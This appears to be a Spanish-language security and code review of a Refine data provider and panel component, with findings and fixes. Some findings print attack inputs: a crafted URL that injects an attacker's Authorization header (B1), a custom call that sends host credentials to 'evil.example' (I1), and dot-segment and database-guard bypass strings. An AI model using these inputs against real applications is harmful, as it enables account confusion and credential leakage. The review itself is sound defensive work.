# Revisión WP1.3 · Data provider + `FilaPanel`

- **Alcance**: `main..wp/1.3-data-provider-panel` (`7e2c082..005aef6`): `packages/react/src/{data,panel,routing}/**`,
  `packages/react/{README.md,package.json}`, la demo `/panel` de `apps/example-web` con su e2e, los guards
  de BD de `apps/example-api/test` y la "Desviación WP1.3" de `docs/WORKPLAN.md`.
- **Revisor**: subtarea Opus nueva, que no implementó WP1.3. Fecha: 2026-12-04.
- **Veredicto**: **merge después de arreglar los B** (un B, B1). Los I pueden ir en este WP o en el
  siguiente que toque el archivo (se indica cuál en cada uno).

## 1. Qué ejecuté

El orquestador ya comprobó `pnpm turbo build typecheck lint test --force` (25/25) y `pnpm e2e`
(32 + 17). No lo repetí entero. Ejecuté:

| Qué | Resultado |
|---|---|
| `vitest run` en `packages/react` | ✅ 75 tests |
| `tsdown` en `packages/react` y lectura de `dist/` | ✅ un archivo por módulo; `'use client'` conservado; `routing/fila-page.js` sin directiva (Server Component); sin `any` propio en los `.d.ts` |
| Probe temporal (vitest, borrado antes del commit) del provider contra `parseListQuery` y casos límite | Hallazgos B1 (indirecto), I1, I3, I4, N1–N7 |
| API en :4530 contra `fila_test_wp13r` + `next dev` en :3530 + Chrome con Playwright (script en el scratchpad, no commiteado) | B1 confirmado en el navegador; routing, back/forward y doble GET en dev verificados (§4) |
| `curl` a la API de WP0.2 con un filtro `id in` | 400 `Filtering by "id" is not allowed`: `getMany` no funciona contra la API actual (I5) |
| Lectura de `@refinedev/core` 5.0.12 (`dist/index.mjs`) | `useMeta`, `prepareQueryContext`, `KeyBuilder`, `useInvalidate`, manejo de `clientConfig` |

Al terminar paré los dos servidores, revertí el `tsconfig.json` que `next dev` reescribe y borré
`.next-wp13r`.

## 2. Hallazgos

### B1 · El query string de la URL del panel se convierte en cabeceras HTTP de la API (incluida `Authorization`)

- **Dónde**: `packages/react/src/data/data-provider.ts:113` (`metaHeaders(init.meta)` se aplica después
  de `options.headers`) y `:353-355`; también `custom` (`:332`, a través de `meta`).
- **Causa**: Refine 5 construye el `meta` de *todas* las llamadas al data provider con `useMeta()`:
  `{ ...resource.meta, ...additionalParams, ...metaFromProp }`, donde `additionalParams` son **los
  parámetros del query string actual** parseados con `qs` (`useParsed().params`, sin `filters`,
  `sorters`, `currentPage` ni `pageSize`). `qs` convierte `?headers[authorization]=x` en
  `{ headers: { authorization: 'x' } }`. El provider trata `meta.headers` como cabeceras por llamada y
  además **ganan** sobre las del host.
- **Escenario (verificado en Chrome contra :3530/:4530)**: abrir
  `/panel/customers/26?headers[authorization]=Bearer%20attacker-token&headers[accept]=text/csv`. Las
  dos peticiones `GET /api/admin/customers/26` salen con `authorization: Bearer attacker-token` y
  `accept: text/csv`, en lugar del token del host. Lo mismo vale para `useCreate`/`useUpdate`/`useDelete`
  y `useCustom`, que también pasan por `useMeta`. Un enlace preparado hace que la víctima cree, edite o
  borre registros **con las credenciales del atacante** (login CSRF: los datos que la víctima escribe
  acaban en la cuenta del atacante), o que se le cambie el tenant, el `accept`… sin que se note en la UI.
  Con `headers: () => ({ authorization: … })` (el caso que la README pone de ejemplo) el valor de la URL
  sustituye al del host.
- **Por qué no lo ven los tests**: el unit test (`data-provider.test.ts:572`) pasa `meta.headers` a
  mano. Ningún test pasa por `useMeta` de Refine con una URL.
- **Arreglo**:
  1. No leer cabeceras de `meta` en los métodos de datos: cualquier clave de `meta` se puede inyectar
     desde la URL. Las cabeceras por petición vienen solo de `options.headers` (estático o función) y,
     en `custom`, de `params.headers`, que Refine toma de las props del hook y no de la URL.
  2. Si se quiere mantener una vía por llamada, aceptar solo valores que `qs` no puede producir (por
     ejemplo `meta.headers instanceof Headers`) y documentarlo.
  3. Test: un `meta` con la forma que produce `qs.parse('headers[authorization]=x')` no cambia ninguna
     cabecera. Test e2e: la petición de `/panel/customers?headers[x-probe]=1` no lleva `x-probe`.
  4. Revisar que ninguna otra clave de `meta` cambie la petición. Hoy solo se leen `signal` y
  `queryContext.signal`, protegidas por `instanceof AbortSignal`.

### I1 · `resolveCustomUrl` deja salir de la API cuando `apiUrl` es la raíz del origen

- **Dónde**: `data-provider.ts:100` (`base = apiUrl.replace(/\/+$/, '')`) y `:371-378`.
- **Escenario**: con `apiUrl: '/'` o `''` (API en la raíz del mismo origen, una configuración normal)
  `base` es `''` y `url.startsWith(`${base}/`)` es `startsWith('/')`, así que
  `custom({ url: '//evil.example/x' })` pasa la comprobación y `fetch` va a `https://evil.example/x`
  con las cabeceras del host (verificado: `resolveCustomUrl('', '//evil.example/x')` →
  `//evil.example/x`). Además, con cualquier `base`, una URL relativa con `..` (`'../../x'` →
  `http://api.test/../../x`) sale del prefijo `apiUrl` dentro del mismo origen. La README y la
  desviación prometen que "cualquier otra cosa se rechaza, porque las cabeceras pueden llevar
  credenciales".
- **Arreglo**: resolver con `new URL(url, baseAbsoluta)` y comparar `origin` y que el `pathname`
  normalizado empiece por el `pathname` de `apiUrl` + `/`. Rechazar segmentos `.`/`..` y `\`. Tests con
  `apiUrl` `'/'`, `''`, `'/api/admin'` y absoluto.

### I2 · `perPage` recortado en silencio: la tabla de Refine pierde registros sin error (para WP1.5)

- **Dónde**: `list-query.ts:53-58`.
- **Escenario**: con `syncWithLocation` (por defecto en `FilaPanel`), `/admin/customers?pageSize=500`.
  Refine guarda `pageSize = 500`, el provider envía `perPage=100` y la respuesta trae 100 filas con
  `total = 200`. Refine calcula `pageCount = ceil(200/500) = 1`: se ven 100 de 200 registros, sin
  paginación ni error. Pasa lo mismo con `currentPage > MAX_PAGE`. Es el escenario I6 del gate F0, que
  antes daba un 400 visible y ahora es un truncado silencioso, justo lo que N7 prohíbe para `off`/`client`.
  La revisión de WP1.0 pidió acotar `pageSize`, pero acotarlo solo en el provider deja desincronizado el
  estado de Refine.
- **Arreglo**: en WP1.5, `ResourceTable` acota `pageSize` (a `whitelist.perPage.options`) y
  `currentPage` en el estado de `useTable` y reescribe la URL. Mientras tanto, conviene documentar en
  `toListQuery` que el recorte solo es una red de seguridad y que la vista debe acotar su estado. Un
  test de WP1.5 con `?pageSize=500`.

### I3 · El provider puede construir queries que `parseListQuery` rechaza, aunque podría evitarlo

- **Dónde**: `list-query.ts:60` y `:82-91` (`toSort`), `:111-112` (`toFilters`) y `:121-133`
  (`boundSearch`).
- **Escenarios** (cada uno comprobado con `parseListQuery` y la whitelist derivada):
  - 4 sorters → `sort=name,email,-createdAt,id` → 400 `At most 3 sort fields`. Se quitan los
    duplicados, pero no se acota a `MAX_SORTERS`, y los sorters de una URL guardada vuelven a dar el
    error de I6 de F0;
  - `$search` con `\u0000` → 400. Es una búsqueda pegada desde otro sitio; el cliente ya acota la
    longitud y los términos, pero no la NUL;
  - `$search` en un resource sin `table.search` → 400 `This resource does not support search`;
  - una condición sin `field` → `"field":"undefined"` → 400 con un mensaje confuso.
- **Arreglo**:
  - acotar `sort` a `MAX_SORTERS` (los primeros ganan) y, si se pasaron `resources`, quitar los campos
    no ordenables de la whitelist del cliente (la revisión de WP1.0 lo dejó como opcional, pero es
    barato y evita un 400 por una URL vieja);
  - quitar las NUL de `search`;
  - no enviar `search` si el resource no tiene campos buscables;
  - lanzar `invalid_request` en una condición sin `field` string.
  - Test: para un conjunto de entradas hostiles de Refine (sorters, filtros desde la URL), toda query
    que el provider envía pasa `parseListQuery`.

### I4 · `relationOptionsParams({ ids: [] })` pide las 50 primeras opciones en vez de ninguna

- **Dónde**: `relation-options.ts:34-41`.
- **Escenario**: un `belongsTo` múltiple o un filtro `select` vacío en WP1.6 llama a
  `useCustom(relationOptionsParams({ resource, relation, ids: [] }))`, que es el uso que la README
  propone. Se genera `{"query":{"ids":""}}` → `?ids=`, y un valor vacío equivale a no enviarlo (§4), así
  que el servidor devuelve las `MAX_OPTIONS` primeras opciones como si fueran las etiquetas del valor
  actual. `fetchRelationOptions` lo evita (`:84`), pero `relationOptionsParams` no. Tampoco acota
  `search` a `MAX_STRING_LENGTH`: un texto pegado de 300 caracteres da 400 en el combobox.
- **Arreglo**: con `ids: []`, lanzar o devolver un marcador para que el caller no haga la petición
  (`enabled: false`); recortar `search` como `boundSearch`. Lo puede hacer WP1.6 al pasar a
  `serializeOptionsQuery` (I5 de WP1.0), pero el contrato actual ya está expuesto.

### I5 · Los tests no prueban el provider contra un servidor real, salvo `getList` sin filtros y `getOne`

- **Hechos**:
  - la API de WP0.2 rechaza `filters=[{"field":"id","operator":"in",…}]` (400, verificado con `curl`):
    `getMany` no funciona contra ninguna API existente;
  - el e2e de `/panel` solo ejercita `getList` (`page`, `perPage`, `sort`) y `getOne`. `search`,
    `filters`, `getMany`, `create`/`update`/`deleteOne`/`deleteMany`, `custom`, la invalidación de caché
    tras una mutación y el mapeo de 422 a un form no pasan por la red ni por los hooks de Refine;
  - los unit tests usan un `fetch` falso, no MSW como pide la aceptación de WP1.3 ("Tests con MSW para
    cada método del provider"), y la desviación no lo menciona. El `fetch` falso es equivalente para la
    serialización, pero
  - ningún test monta `<Refine>` con el provider: el arreglo del doble GET (`meta.signal`), el
    `instanceof QueryClient` y el `useMeta` de B1 solo se comprueban a mano o en el e2e de producción.
- **Arreglo**:
  - en WP1.2, un test de contrato que ejecute `createFilaDataProvider` contra el `FilaModule` real (todos
    los métodos, incluidos `getMany` troceado, `deleteMany` y `options`);
  - en este WP, un test con `@testing-library/react` que monte `FilaPanel`/`Refine` con el provider y
    compruebe que `meta.signal` llega a `fetch`, que un 404 no se reintenta y B1;
  - documentar el cambio de MSW a `fetch` falso en la desviación, o usar MSW.

### N1 · Un `headers()` que lanza no da un `FilaHttpError`
`data-provider.ts:112`. Si la función de cabeceras del host lanza (por ejemplo, un refresh de token
fallido), el `Error` original sale del provider, contra "Every rejection is a `FilaHttpError`".
`describeError` muestra "Unexpected error" y la política de reintentos no lo reconoce. Arreglo: envolverla
y devolver `clientError('network' | 'invalid_request', …)`, o documentar la excepción.

### N2 · `getMany` sin límite de concurrencia
`data-provider.ts:213-226`. 5 000 ids → 50 peticiones simultáneas (medido). Con `useMany` desde columnas
(≤ 100 filas) es 1 petición, así que hoy no importa. Arreglo: un tope (por ejemplo, 4 en paralelo) o un
máximo de ids por llamada.

### N3 · Ids `.` y `..` reescriben la URL
`data-provider.ts:105-107`. `encodeURIComponent` no codifica `.`, y la normalización de URL WHATWG trata
`.`, `..`, `%2e` y `%2e%2e` como segmentos de punto: `getOne({ id: '..' })` → `GET /api/admin/`;
`getOne({ id: '.' })` → `GET /api/admin/customers/` (la lista, que `expectRecord` acepta como record).
`stringId()` admite esos ids. Arreglo: en core, que `stringId` rechace `.` y `..` (no hay codificación
que lo evite), y que el provider lance `invalid_request` si los recibe.

### N4 · Un cuerpo en un `GET` de `custom` se reporta como error de red y se reintenta
`data-provider.ts:328-334`. `fetch` lanza `TypeError` con `GET`/`HEAD` y cuerpo, y se convierte en
`network`, que se reintenta dos veces. Es un error de programación: `invalid_request` antes de llamar a
`fetch`.

### N5 · El cuerpo leído con `.catch(() => '')`
`data-provider.ts:137`. Si la conexión cae a mitad del cuerpo de un 2xx, el resultado es
`invalid_response` (sin reintento) en vez de `network`. Arreglo: si falla `text()` y la señal no está
abortada, `network`.

### N6 · `getMany` pierde registros si el id llega con otra forma que la canónica
`data-provider.ts:228-235`. Reordena con `String(record.id)`: un UUID en mayúsculas o un id `"7"`
frente a `7` no casan, y el registro se omite (verificado con un UUID en mayúsculas → `data: []`).
Arreglo: normalizar con el codec del resource (`resource.id.filterSchema`) si se pasaron `resources`.

### N7 · `boundSearch` sin `resources` corta a 8 términos una búsqueda que no se parte en términos
`list-query.ts:65`. Sin `resources` (un host que crea el provider a mano), `splitTerms` es `true` por
defecto. Con un resource `splitSearchTerms: false`, una frase de 9 palabras se envía recortada a 8 y
cambia el resultado sin aviso. Arreglo: documentarlo en `FilaDataProviderOptions.resources`, o no
recortar términos si no se conoce el resource.

### N8 · `warnWhenUnsavedChanges: true` por defecto, sin un notifier que lo use
`fila-panel.tsx:85`. `@refinedev/nextjs-router/app` no trae `UnsavedChangesNotifier` (desviación
WP0.2), así que la opción no hace nada y la README la presenta como un default. Arreglo: en WP1.6,
mover al paquete el notifier de WP0.2 y montarlo en `FilaPanel`; mientras tanto, anotarlo en la README.

### N9 · `deleteMany` ignora `count`
`data-provider.ts:315`. Devuelve todos los ids como borrados aunque `count < ids.length` (ids fuera del
scope o ya borrados). La notificación de Refine dice "N deleted". Arreglo: exponer `count` (por ejemplo
en `meta` de la respuesta, o como `data.length`) para que WP1.5 avise.

### N10 · El provider y el contexto se recrean en cada render con opciones inline
`fila-panel.tsx:119-145`. `dataProviderOptions={{ headers: () => … }}` o `resources`/`views` inline
crean un provider, un `Map` y recursos de Refine nuevos en cada render. La README lo avisa para
`resources`, no para `headers`/`fetch`/`views`. Arreglo: documentarlo, o guardar las funciones en un ref
(`useLatest`).

### N11 · Guards de BD de los e2e: el cambio es seguro, pero la regex no está anclada (preexistente)
`apps/example-api/test/{customers,health}.e2e-spec.ts`, `playwright-seed.ts:10`. El cambio solo añade
`fila_test_[a-z0-9]+`. Comprobado: rechaza `fila_dev`, `fila_testx`, `fila_test-x` y `fila_test_WP`. No
abre `fila_dev` con una URL normal. La regex, ya antes de este WP, busca `/fila_test` en **cualquier
parte** de la URL, así que `…/fila_dev?host=/tmp/fila_test` o `…/fila_dev?x=/fila_test_a` pasan el guard.
Hace falta una URL rara, pero un guard de seguridad debería comparar
`new URL(url).pathname === '/fila_test'` o `/^\/fila_test(_[a-z0-9]+)?$/`. Además, `db:prepare:e2e`
ejecuta `prisma migrate deploy` antes del guard del seed, y el `webServer` de la API de Playwright no
tiene guard (preexistente). Lo puede arreglar WP1.2 al tocar esos tests.

### N12 · Detalles de API pública
- `FilaHttpError extends HttpError`, que es `Record<string, any>`: `error.cualquierCosa` es `any`. Viene
  de Refine, pero choca con "sin `any` en la API pública". Se puede aceptar y documentar.
- `FilaResourceViewMap` está indexado por `string`: un typo en `resourceViews={{ order: … }}` no da error
  de tipos. Con `FilaPanel` genérico sobre los nombres de `resources` se detectaría.
- `/panel/customers/%31` resuelve al registro 1 (Next decodifica `params`): una segunda URL para el mismo
  registro, inocua. Si se quiere una sola forma, `FilaView` puede redirigir a `urls.show(resource, id)`
  cuando el segmento no es `format(id)`.

## 3. Cumplimiento de WP1.3 y de las condiciones heredadas

| Requisito | Estado |
|---|---|
| Sin reintentos en 4xx (F0 I6) | ✅ `shouldRetryRequest`; el `failureCount` de RQ v5 empieza en 0 → como mucho 2 reintentos. e2e de un solo request en 404 |
| `credentials` y cabeceras configurables | ✅, pero ver B1 (las cabeceras por llamada se pueden inyectar desde la URL) |
| `getMany` (por `in` sobre el id) y `custom` | ✅ en unit tests. `getMany` aún no tiene servidor que lo acepte (I5). `custom` con un hueco (I1) |
| Modos de paginación (N7) | ✅ `off`/`client` → `page=1&perPage=100` y `too_many_records`. En `server`, ver I2 |
| `_form` y errores sin campo visibles (I7) | ✅ en el provider (`errors` íntegro) y con `getFormErrors`. La UI es de WP1.6 |
| Investigar el doble GET en dev (U1) | ✅ explicado y resuelto (§4) |
| `FilaPage` elige la vista con sus `params`, nunca con `useResourceParams()` | ✅ (§4) |
| `$search` → `search` antes de `serializeListQuery`; `pageSize`/`search` acotados | ✅; ver I3 para `sort` |
| `@fila-ts/core` peer | ✅ (`workspace:^`, dev `workspace:*`) |
| Tests MSW por método | ⚠️ `fetch` falso, desviación no documentada (I5) |

## 4. Verificado y correcto

- **Serialización**: orden `page, perPage, sort, search, filters`; `$search` sacado con
  `extractSearchFilter` antes de serializar; la búsqueda se recorta sin partir pares surrogate; los
  filtros se normalizan con `normalizeFilters`. Un operador fuera del protocolo se rechaza sin enviar la
  petición. Los grupos `and`/`or` conservan `key`.
- **`getMany`**: trozos de ≤ `MAX_IN_VALUES` ids y ≤ 4096 caracteres codificados (siempre por debajo
  de los 10 000 sin codificar de `MAX_FILTERS_PARAM_LENGTH`, incluso con ids no ASCII de 255 unidades);
  `perPage=MAX_PER_PAGE` ≥ el tamaño del trozo; sin repetidos; el resultado sigue el orden pedido. Las
  queries generadas pasan `parseListQuery`.
- **Errores**:
  - un cuerpo del protocolo se reenvía con el status de la respuesta, no el del cuerpo;
  - un cuerpo que no es del protocolo (HTML, `errors` mal formado) da un mensaje genérico por status:
    comprobado con `errors: { sort: 'not-an-array' }` → `"Bad request"`;
  - `statusCode: 0` con `code` propio para los errores de cliente;
  - `AbortError` se conserva;
  - las mutaciones no se reintentan.
- **Refine 5.0.12**:
  - `clientConfig instanceof QueryClient` → Refine usa la instancia del panel. `@tanstack/react-query`
    es peer de `@refinedev/core` y de `@fila-ts/react`, así que hay una sola clase;
  - los defaults de Refine (`refetchOnWindowFocus: false`, `keepPreviousData`) se mantienen;
  - `prepareQueryContext` pone `signal` en `meta` en `getList`/`getOne`/`getMany`/`custom`, como dice
    la desviación;
  - las claves de caché pasan el id por `String(id)`, así que el id numérico del codec y el de los
    records comparten la clave de detalle;
  - la invalidación es por nombre de resource (= identifier), con `refetchType: 'active'`. Las
    instancias ocultas se refrescan al volver a mostrarse.
- **Navegador (`next dev`, :3530)**:
  - cada carga hace dos GET, el primero `net::ERR_ABORTED` (StrictMode); en producción hay uno (e2e);
  - `/panel/customers/1%2Fedit`, `/create/edit`, `/__proto__`, `/customers/toString` y
    `/customers/2147483648` dan "Page not found" sin llamadas a la API;
  - ida y vuelta con atrás/adelante (lista → show → edit → atrás ×2 → adelante ×2 → products → atrás):
    cada paso muestra un solo `h1` visible y el correcto, aunque haya 3 en el DOM (instancias ocultas);
  - sin avisos de hidratación ni errores en la consola, salvo el 404 esperado de products.
- **Routing**: `resolveFilaRoute` usa `Map` (sin claves de prototipo), parsea el id con el codec y da
  prioridad a `create`. `FilaView` usa como `key` la ruta, así que nunca reutiliza el estado de otra
  vista. `FilaPage` lee `params` dentro de `<Suspense>`.
- **Empaquetado**:
  - las condiciones `@fila-ts/source`/`development` no cambian;
  - `publishConfig` no las incluye;
  - `sideEffects: ["*.css"]` y build `unbundle` (tree-shakeable);
  - el paquete no importa `next/link`;
  - los `.d.ts` emitidos no tienen `any` propio (solo el heredado de Refine, N12).
- **Superficie para WP1.5/1.6**: las vistas reciben `resource` e `id` ya parseado; `useFilaRoute`,
  `useFilaUrls`, `getFormErrors`, `fetchRelationOptions` y `toListQuery` alcanzan para `ResourceTable` y
  `ResourceForm`, con los avisos de I2 e I4.
- **Guards de BD**: el cambio no permite `fila_dev` con URLs normales (N11 es preexistente).

## 5. Qué hacer antes del merge

1. B1: dejar de leer cabeceras de `meta` (o aceptar solo `Headers`), con un test que use la forma de
   `qs` y un e2e con `?headers[…]`.
2. Recomendado en este WP, porque son pocas líneas: I1 (URL de `custom`) e I3 (acotar `sort`, NUL en la
   búsqueda).
3. Anotar en la desviación WP1.3: el cambio de MSW a `fetch` falso (I5), I2 como tarea de WP1.5 e I4
   para WP1.6.
